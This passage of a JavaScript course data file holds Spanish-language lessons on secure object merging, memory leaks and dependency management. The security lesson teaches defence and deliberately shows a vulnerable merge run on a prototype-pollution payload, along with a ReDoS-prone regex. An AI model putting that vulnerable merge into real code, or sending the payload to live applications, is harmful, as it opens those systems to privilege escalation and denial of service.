    objective: "escribir un merge de objetos que resista claves maliciosas y explicar por qué nunca se evalúan datos del usuario.",
    blocks: [
      {
        type: "p",
        text: "Tu API recibe las preferencias del usuario como JSON y las combina con las preferencias por defecto usando una función de merge. Un atacante envía `{\"__proto__\": {\"esAdmin\": true}}`. Minutos después, `usuario.esAdmin` es `true` para todos los usuarios del sistema, aunque nadie lo haya configurado.",
      },
      {
        type: "term",
        term: "Prototype pollution",
        definition: "un ataque que logra escribir propiedades en el prototipo compartido por todos los objetos, de modo que aparecen en todos a la vez.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "Recuerda la receta familiar: si no la sabes, se la preguntas a la abuela. Ahora imagina que alguien logra escribir en el cuaderno de la abuela. Desde ese momento, toda la familia «sabe» lo que escribió el intruso, sin que nadie lo haya anotado en su propio cuaderno.",
      },
      { type: "h2", text: "Cómo pasa" },
      {
        type: "code",
        lang: "js",
        code: `function mergeInseguro(destino, origen) {
  for (const clave in origen) {
    if (typeof origen[clave] === "object" && origen[clave] !== null) {
      destino[clave] ??= {};             // si no existe, crea un objeto
      mergeInseguro(destino[clave], origen[clave]);
    } else {
      destino[clave] = origen[clave];
    }
  }
  return destino;
}

mergeInseguro({}, JSON.parse('{"__proto__": {"esAdmin": true}}'));
console.log({}.esAdmin); // true: todos los objetos son «admin»`,
      },
      {
        type: "p",
        text: "`JSON.parse` crea una propiedad real llamada `__proto__`. Al recorrerla, `destino[\"__proto__\"]` no es una propiedad común: es el prototipo de `destino`, o sea `Object.prototype`. El merge escribe `esAdmin` ahí, y como casi todos los objetos heredan de `Object.prototype`, todos lo ven.",
      },
      {
        type: "check",
        question: "¿Por qué `{}.esAdmin` da `true` si ese objeto vacío se creó después y nadie le asignó nada?",
        options: [
          "Porque `JSON.parse` modifica todos los objetos que existen en ese momento y en adelante.",
          "Porque al leer `esAdmin`, el objeto no la tiene y la busca en su prototipo, donde el ataque la escribió.",
          "Porque `{}` es una copia del último objeto que se creó en el programa, y ese justo era el que tenía `esAdmin: true`.",
        ],
        answer: 1,
        explanation: "Es la cadena de prototipos en acción: la lectura sube hasta `Object.prototype`, que quedó contaminado. Por eso el ataque afecta a objetos que ni existían cuando ocurrió.",
      },
      { type: "h2", text: "Un merge que resiste" },
      {
        type: "code",
        lang: "js",
        code: `const PROHIBIDAS = new Set(["__proto__", "constructor", "prototype"]);
const esPlano = (v) => v !== null && typeof v === "object" && !Array.isArray(v);

function mergeSeguro(destino, origen) {
  const resultado = { ...destino };
  for (const [clave, valor] of Object.entries(origen)) {
    if (PROHIBIDAS.has(clave)) continue;           // descarta claves peligrosas
    resultado[clave] = esPlano(valor) && esPlano(resultado[clave])
      ? mergeSeguro(resultado[clave], valor)
      : valor;
  }
  return resultado;
}`,
        caption: "Se saltean las claves especiales y se devuelve un objeto nuevo sin modificar los recibidos.",
      },
      {
        type: "list",
        items: [
          "Descarta `__proto__`, `constructor` y `prototype` en cualquier merge, copia o asignación por ruta.",
          "Para diccionarios con claves del usuario, usa `Map` o `Object.create(null)`, que no tiene prototipo.",
          "Valida la forma de la entrada con un esquema (por ejemplo, con Zod) y rechaza propiedades desconocidas.",
          "Para saber si una propiedad es propia, usa `Object.hasOwn(obj, clave)`.",
        ],
      },
      {
        type: "term",
        term: "Entrada no confiable",
        definition: "cualquier dato que viene de afuera de tu código: formularios, URLs, cuerpos de pedidos, archivos subidos, respuestas de otros servicios.",
      },
      { type: "h2", text: "Nunca evalúes datos ajenos" },
      {
        type: "p",
        text: "`eval(texto)` y `new Function(texto)` ejecutan un texto como código. Con datos del usuario, es entregarle tu programa: puede leer secretos, borrar datos o hacer pedidos en tu nombre. Ni siquiera para «una calculadora simple». El módulo `vm` de Node tampoco es una caja de seguridad.",
      },
      {
        type: "term",
        term: "eval",
        definition: "una función que toma un texto y lo ejecuta como código JavaScript. Con datos externos, es una de las vulnerabilidades más graves posibles.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Cuidado también con expresiones regulares mal armadas, como `/(a+)+$/`: con ciertos textos tardan muchísimo y bloquean el único hilo. Un atacante puede usarlo para colgar tu servidor (ataque ReDoS). Limita el largo de la entrada antes de aplicar expresiones complejas.",
      },
      {
        type: "try",
        prompt: "Una app de presupuestos deja escribir fórmulas como «precio * 1.21». La versión actual hace `eval(formula)`. ¿Qué le propondrías al equipo?",
        answer: "Eliminar el `eval`. Si las fórmulas son simples, escribir un pequeño intérprete que acepte solo números, nombres de variables conocidos y los operadores `+ - * /`, o usar una librería mantenida de expresiones matemáticas que no ejecute JavaScript. Todo lo que no sea parte de esa gramática se rechaza. Así un texto como `fetch(...)` nunca llega a ejecutarse.",
      },
      {
        type: "check",
        question: "Necesitas guardar un conteo por palabra de lo que escriben los usuarios, y alguien podría escribir la palabra «__proto__». ¿Qué estructura es más segura?",
        options: [
          "Un objeto literal `{}`, porque es lo más simple y las claves de texto nunca chocan con nada.",
          "Un `Map`, porque sus claves son datos y no tocan ningún prototipo.",
          "Un array de palabras, contando con `filter` cada vez.",
        ],
        answer: 1,
        explanation: "En un objeto común, `conteo[\"__proto__\"]` es el prototipo, no una clave más. En un `Map`, «__proto__» es una clave como cualquier otra. Es una de las razones para usar `Map` en diccionarios con claves externas.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tu código ya es correcto y seguro. Falta que sea rápido y no consuma cada vez más memoria con el paso de las horas. En la próxima lección vas a encontrar y arreglar fugas de memoria.",
      },
    ],
    keyTakeaways: [
      "Prototype pollution escribe en `Object.prototype` y contamina a todos los objetos a la vez.",
      "En merges y copias, descarta `__proto__`, `constructor` y `prototype`, y no modifiques los objetos recibidos.",
      "Para diccionarios con claves externas, usa `Map` o `Object.create(null)`, y valida con un esquema.",
      "Nunca ejecutes datos ajenos con `eval` o `new Function`.",
    ],
    practice: ["javascript-merge-profundo-seguro"],
  },
  {
    slug: "javascript-memoria-rendimiento-y-motor-v8",
    title: "Memoria y rendimiento",
    summary: "Cómo libera memoria el motor, las fugas más comunes y cómo arreglarlas, qué optimiza V8 y por qué medir antes de optimizar.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 8,
    module: "En producción",
    objective: "encontrar y corregir una fuga de memoria típica y decidir qué medir antes de optimizar.",
    blocks: [
      {
        type: "p",
        text: "Un panel de ventas queda abierto todo el día en la computadora del local. A la mañana funciona bien; a la tarde, cada clic tarda un segundo y la pestaña usa varios GB de memoria. Nadie cambió nada. El código guarda cosas que ya no necesita y nunca las suelta.",
      },
      {
        type: "term",
        term: "Recolector de basura",
        definition: "la parte del motor que libera automáticamente la memoria de los objetos que ya ningún código puede alcanzar.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "El recolector es como el personal de limpieza de un bar: retira los vasos de las mesas vacías. Pero si alguien deja su abrigo en una silla, esa mesa parece ocupada y nadie la limpia. Una fuga de memoria es una referencia olvidada que mantiene «ocupado» algo que ya nadie usa.",
      },
      { type: "h2", text: "Cuándo se libera la memoria" },
      {
        type: "p",
        text: "No liberas memoria a mano. El motor revisa qué objetos se pueden alcanzar desde el código que sigue vivo: variables globales, funciones en ejecución, listeners registrados, temporizadores activos. Todo lo que no se puede alcanzar se libera. El problema son las referencias que siguen vivas sin que lo sepas.",
      },
      {
        type: "term",
        term: "Fuga de memoria",
        definition: "memoria que tu programa ya no usa pero que no se libera, porque algo sigue apuntando a ella. Crece con el tiempo hasta volver lenta la app.",
      },
      {
        type: "code",
        lang: "js",
        code: `// ✘ Fuga: cada vez que se abre el panel se agrega un listener nuevo
function abrirPanel(datosGrandes) {
  window.addEventListener("resize", () => dibujar(datosGrandes));
}

// ✔ Se limpia al cerrar: abort() quita todos los listeners con esa señal
function abrirPanelBien(datosGrandes) {
  const control = new AbortController();
  window.addEventListener("resize", () => dibujar(datosGrandes), { signal: control.signal });
  const id = setInterval(() => refrescar(datosGrandes), 5000);
  return function cerrar() {
    control.abort();
    clearInterval(id);
  };
}`,
      },
      {
        type: "p",
        text: "En la primera versión, cada listener es un closure que guarda `datosGrandes`. Como `window` nunca desaparece, el listener tampoco, y los datos quedan en memoria para siempre. Abrir el panel diez veces suma diez copias. En la segunda, `cerrar()` quita el listener y el temporizador, y el recolector puede liberar los datos.",
      },
      {
        type: "list",
        items: [
          "Listeners y temporizadores que nunca se quitan.",
          "Cachés en un `Map` o un array que crecen sin límite.",
          "Variables globales o de módulo que acumulan datos.",
          "Closures que guardan objetos enormes que ya no se usan.",
        ],
      },
      {
        type: "check",
        question: "Una app guarda en un `Map` global el resultado de cada búsqueda, para no repetirla. Después de horas de uso, se vuelve lenta. ¿Qué arreglo tiene sentido?",
        options: [
          "Cambiar el `Map` por un objeto literal, que ocupa menos memoria por cada búsqueda guardada.",
          "Ponerle un límite a la caché, por ejemplo guardar solo las últimas 100 búsquedas y borrar las viejas.",
          "Llamar al recolector de basura a mano cada minuto, para que libere todo lo que el `Map` fue acumulando.",
        ],
        answer: 1,
        explanation: "Una caché sin límite es una fuga con buena intención: mientras esté en el `Map`, nada se libera. No se puede forzar al recolector desde el código normal; la solución es dejar de apuntar a lo que sobra.",
      },
      { type: "h2", text: "Qué optimiza V8 (y qué no hace falta)" },
      {
        type: "p",
        text: "V8 compila al vuelo las funciones que más se ejecutan a código de máquina muy rápido, apostando a que los datos tendrán siempre la misma forma. Si una función siempre recibe objetos con las mismas propiedades en el mismo orden, la apuesta sale bien. Si recibe formas distintas cada vez, tiene que volver atrás y es más lenta.",
      },
      {
        type: "term",
        term: "Compilación JIT",
        definition: "cuando el motor traduce a código de máquina, mientras el programa corre, las funciones que más se usan, para que se ejecuten más rápido.",
      },
      {
        type: "callout",
        tone: "tip",
        text: "Crea los objetos del mismo tipo siempre con las mismas propiedades, en el mismo orden (una clase o una función fábrica lo logra sola). Evita agregar o borrar propiedades después con `delete`. No necesitas más trucos que esos: el resto lo hace el motor.",
      },
      {
        type: "try",
        prompt: "Alguien del equipo propone reescribir todos los `map` y `filter` de la app con bucles `for` «porque son más rápidos». ¿Qué le preguntarías antes de aceptar?",
        answer: "¿Dónde está la lentitud, medida? Antes de optimizar hay que medir: en DevTools, la pestaña Rendimiento muestra qué funciones ocupan el tiempo y marca las tareas largas, y la de Memoria permite comparar capturas para encontrar fugas. Si un `map` sobre 200 elementos no aparece en la medición, reescribirlo empeora la legibilidad sin ganar nada.",
      },
      {
        type: "check",
        question: "La página tarda en responder a los clics. En la grabación de rendimiento ves una tarea de 800 ms al cargar un reporte. ¿Qué haces primero?",
        options: [
          "Reescribir todo el proyecto en otro lenguaje más rápido, porque JavaScript no da para reportes.",
          "Mirar qué función ocupa esos 800 ms y dividir ese trabajo, posponerlo o llevarlo a un Web Worker.",
          "Agregar `async` a todas las funciones del reporte para que ninguna bloquee la página.",
        ],
        answer: 1,
        explanation: "Una tarea larga bloquea el hilo y los clics esperan. La medición te dice qué función es; después decides si se puede hacer menos trabajo, en partes o en otro hilo. Agregar `async` no hace que un cálculo deje de ocupar el hilo.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Tu código es correcto, seguro y eficiente. Queda el último paso: llevarlo a los usuarios. En la lección final vas a ver cómo se manejan las dependencias, qué hace el build y qué revisar antes de publicar.",
      },
    ],
    keyTakeaways: [
      "El recolector libera lo que ya no se puede alcanzar; una fuga es una referencia olvidada.",
      "Las fugas típicas: listeners y temporizadores sin limpiar, cachés sin límite y globales que acumulan.",
      "Limpia con `AbortController` (opción `signal` de `addEventListener`) y `clearInterval`.",
      "Mide con DevTools antes de optimizar; mantén la misma forma en los objetos del mismo tipo.",
    ],
  },
  {
    slug: "javascript-dependencias-build-y-despliegue",
    title: "Dependencias, build y despliegue",
    summary: "Instala dependencias de forma reproducible, cuídate de paquetes maliciosos, entiende qué hace el build y repasa los errores comunes antes de publicar.",
    skillId: "javascript",
    level: "avanzado",
    minutes: 9,
    module: "En producción",
    objective: "instalar dependencias de forma reproducible, explicar qué hace el build y revisar una lista de errores comunes antes de publicar.",
    blocks: [
      {
        type: "p",
        text: "Instalaste una librería para formatear fechas y tu proyecto ahora tiene 300 paquetes en `node_modules`. En tu compu funciona; en el servidor, la misma instalación trae una versión distinta de un paquete y la app falla. Y un mes después te enteras de que uno de esos 300 paquetes fue publicado por un atacante.",
      },
      {
        type: "term",
        term: "npm y package.json",
        definition: "npm es el gestor de paquetes de JavaScript: descarga librerías de otros. `package.json` es el archivo que lista qué paquetes usa tu proyecto y sus comandos.",
      },
      {
        type: "term",
        term: "Lockfile",
        definition: "un archivo (`package-lock.json` en npm) que anota la versión exacta de cada paquete instalado, incluidas las dependencias de tus dependencias.",
      },
      {
        type: "callout",
        tone: "analogy",
        text: "`package.json` es como una lista de compras que dice «leche entera». El lockfile es el ticket que dice exactamente qué marca, qué lote y qué fecha compraste. Si quieres que la torta salga igual en otra cocina, le mandas el ticket, no la lista.",
      },
      { type: "h2", text: "Instalaciones reproducibles" },
      {
        type: "code",
        lang: "json",
        code: `{
  "name": "tienda",
  "type": "module",
  "scripts": {
    "dev": "vite",
    "test": "vitest run",
    "build": "vite build"
  },
  "dependencies": { "date-fns": "^4.1.0" },
  "devDependencies": { "vite": "^8.0.0", "vitest": "^5.0.0" }
}`,
        caption: "El ^ acepta versiones compatibles más nuevas; el lockfile fija cuál se instaló de verdad.",
      },
      {
        type: "p",
        text: "`dependencies` es lo que tu app necesita para funcionar; `devDependencies`, lo que solo usas al desarrollar, como herramientas de test y build. `scripts` define comandos: `npm run build`, `npm test`. Sube siempre el lockfile al repositorio. En los servidores y en el CI (la integración continua: un servidor que corre tus tests en cada cambio), instala con `npm ci`, que respeta el lockfile al pie de la letra.",
      },
      {
        type: "check",
        question: "En tu compu el proyecto anda, pero en el servidor de CI falla porque se instaló otra versión de una librería. ¿Qué es lo más probable?",
        options: [
          "Que el servidor de CI tiene poca memoria y npm instaló otra versión que ocupa menos.",
          "Que el lockfile no está en el repositorio, o que el CI usa `npm install` en lugar de `npm ci`.",
          "Que hay que borrar `package.json` y dejar que el CI resuelva las versiones correctas por su cuenta.",
        ],
        answer: 1,
        explanation: "Sin lockfile, cada instalación elige la versión más nueva que acepte el `^`, y puede ser distinta de la tuya. `npm ci` instala exactamente lo del lockfile, así cada máquina tiene lo mismo.",
      },
      { type: "h2", text: "La cadena de suministro" },
      {
        type: "p",
        text: "Cada paquete que instalas es código de otra persona que corre con tus permisos, y además puede ejecutar scripts al instalarse. Los ataques reales incluyen paquetes con nombres casi iguales a uno popular, cuentas de mantenedores robadas y versiones nuevas con código malicioso escondido.",
      },
      {
        type: "list",
        items: [
          "Antes de agregar un paquete, pregúntate si lo necesitas: muchas cosas ya las trae el lenguaje.",
          "Revisa que el nombre sea exacto y que el paquete tenga mantenimiento activo.",
          "Corre `npm audit` en el CI para detectar versiones con vulnerabilidades conocidas.",
          "Usa una herramienta de actualizaciones automáticas (como Dependabot o Renovate) y revisa cada cambio.",
        ],
      },
      { type: "h2", text: "Qué hace el build" },
      {
        type: "p",
        text: "En el navegador, enviar cientos de archivos sueltos sería lento. Una herramienta de build, como Vite, toma tus módulos y sus dependencias y produce pocos archivos optimizados: une lo que va junto, quita lo que no se usa y minifica. Lo que publicas es la carpeta que genera `npm run build`, no tu código fuente.",
      },
      {
        type: "term",
        term: "Minificar",
        definition: "achicar el código quitando espacios, comentarios y acortando nombres, para que pese menos y descargue más rápido. Sigue haciendo lo mismo.",
      },
      {
        type: "diagram",
        caption: "Del código que escribes al que descarga el usuario.",
        layout: "flow",
        nodes: [
          { label: "Tus módulos", sub: "src/*.js" },
          { label: "npm ci", sub: "dependencias exactas" },
          { label: "Tests", sub: "npm test" },
          { label: "Build", sub: "unir, recortar, minificar", highlight: true },
          { label: "Publicar", sub: "carpeta dist/" },
        ],
      },
      {
        type: "p",
        text: "Como el código minificado es ilegible, el build puede generar source maps: archivos que traducen cada línea minificada a tu código original, para que los errores en producción muestren tu archivo y tu línea. Cuida no publicar secretos: todo lo que va al navegador lo puede leer cualquiera, incluidas las variables de entorno que el build inserte.",
      },
      {
        type: "try",
        prompt: "Antes de publicar, repasa esta lista de errores comunes de la ruta y marca cuáles podrían estar en tu proyecto: `==` en lugar de `===`, `||` donde iba `??`, `sort()` sin comparador, `this` perdido en un callback, `await` dentro de `forEach`, `fetch` sin revisar `ok`, `catch` vacío, `innerHTML` con datos ajenos, listeners sin limpiar.",
        answer: "Muchos se detectan solos con herramientas: un linter como ESLint marca `==`, promesas sin manejar y otras trampas en el editor; los tests atrapan lo que el linter no ve. Una buena práctica es correr linter y tests en el CI antes de cada despliegue, para que ningún error de esta lista llegue a producción sin que alguien lo vea.",
      },
      {
        type: "callout",
        tone: "warning",
        text: "Nunca pongas claves privadas, como la clave secreta de una pasarela de pagos, en código que corre en el navegador, aunque esté minificado. Minificar no es esconder: cualquiera puede abrir las DevTools y leerlo. Los secretos viven solo en el servidor.",
      },
      {
        type: "check",
        question: "¿Cuál de estos pasos va en el CI antes de publicar una app de JavaScript?",
        options: [
          "`npm install` para traer las últimas versiones de todo, y publicar apenas termine.",
          "`npm ci`, linter, tests y `npm run build`, y publicar solo si todo pasa.",
          "Copiar la carpeta `node_modules` de tu compu al servidor.",
        ],
        answer: 1,
        explanation: "`npm ci` reproduce las dependencias exactas, el linter y los tests frenan errores conocidos y el build genera lo que se publica. `npm install` puede traer versiones distintas, y copiar `node_modules` arrastra archivos de tu sistema.",
      },
      { type: "h2", text: "Lo que viene" },
      {
        type: "p",
        text: "Terminaste la ruta: ya puedes leer y escribir JavaScript moderno, asíncrono, seguro y probado. Desde aquí, TypeScript le suma tipos a todo lo que aprendiste, Node.js lo lleva al servidor y React, Vue o Svelte, a interfaces completas.",
      },
    ],
    keyTakeaways: [
      "`package.json` lista dependencias y comandos; el lockfile fija las versiones exactas: súbelo siempre.",
      "En CI y servidores instala con `npm ci`, y revisa dependencias con `npm audit`.",
      "Cada paquete es código ajeno con tus permisos: agrega pocos y elígelos con cuidado.",
      "El build une, recorta y minifica; lo que va al navegador lo puede leer cualquiera, así que nada de secretos.",
    ],
  },
];

export default lessons;
